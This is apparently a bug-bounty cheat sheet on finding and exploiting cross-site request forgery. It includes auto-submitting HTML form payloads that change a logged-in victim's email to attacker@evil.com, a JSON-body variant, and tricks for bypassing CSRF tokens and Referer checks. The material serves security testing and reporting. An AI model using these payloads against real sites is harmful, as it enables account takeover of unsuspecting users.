# CSRF - Cross-Site Request Forgery

## Discovering & Exploiting CSRF Vulnerabilities

CSRF tricks a logged-in user into making unintended requests to a site where they're authenticated. The request carries their session cookie automatically — the server can't distinguish it from a legitimate request if there's no CSRF token.

### What makes a request CSRF-able

- State-changing action (password change, email change, money transfer, account deletion)
- No CSRF token in the request
- No `Origin`/`Referer` check (or bypassable)
- Cookie-based authentication (cookies are sent automatically by the browser)

### Finding CSRF candidates

In Burp Proxy History, look for POST requests that:
- Change account settings
- Perform financial actions
- Create/modify/delete resources
- Have no `csrf_token` or `_token` parameter in the body

### Confirming the vulnerability

Right-click any request in Burp → Engagement Tools → Generate CSRF PoC

Burp generates an HTML form that auto-submits the request. Open it in a browser while logged into the target — if the action executes, it's vulnerable.

### Manual PoC

```html
<!-- csrf_poc.html -->
<html>
<body onload="document.forms[0].submit()">
    <form action="https://targetsite.com/account/change-email" method="POST">
        <input type="hidden" name="new_email" value="attacker@evil.com">
    </form>
</body>
</html>
```

Open this while authenticated on the target → email changes to attacker's.

### CSRF with JSON body

Modern APIs accept JSON, which browsers don't send with `Content-Type: application/json` in cross-origin requests by default. But some servers accept `text/plain` content type with a JSON body:

```html
<form action="https://api.targetsite.com/account/update" method="POST" enctype="text/plain">
    <input name='{"email":"attacker@evil.com","ignore":"' value='"}'>
</form>
```

This sends: `{"email":"attacker@evil.com","ignore":"="}`  — valid JSON if the server parses loosely.

### CSRF token bypass techniques

**Token not tied to session** — if the same token works across sessions, steal it from a public page and use it in the PoC.

**Token not validated** — some apps include a CSRF token in the form but never check it server-side. Remove it from the request and see if it still works.

**Referrer-based protection bypass**:

```
# If server checks Referer must contain targetsite.com:
# Host the PoC at: https://attacker.com/targetsite.com/csrf.html
# Or use: <meta name="referrer" content="no-referrer"> to suppress Referer entirely
```

### Impact and reporting

CSRF impact depends on what the vulnerable action does:
- Password/email change → account takeover → High/Critical
- Transfer funds → Critical
- Delete account → High
- Update preferences → Low/Medium

---

_@kayShahbaaz (kayn0x)_
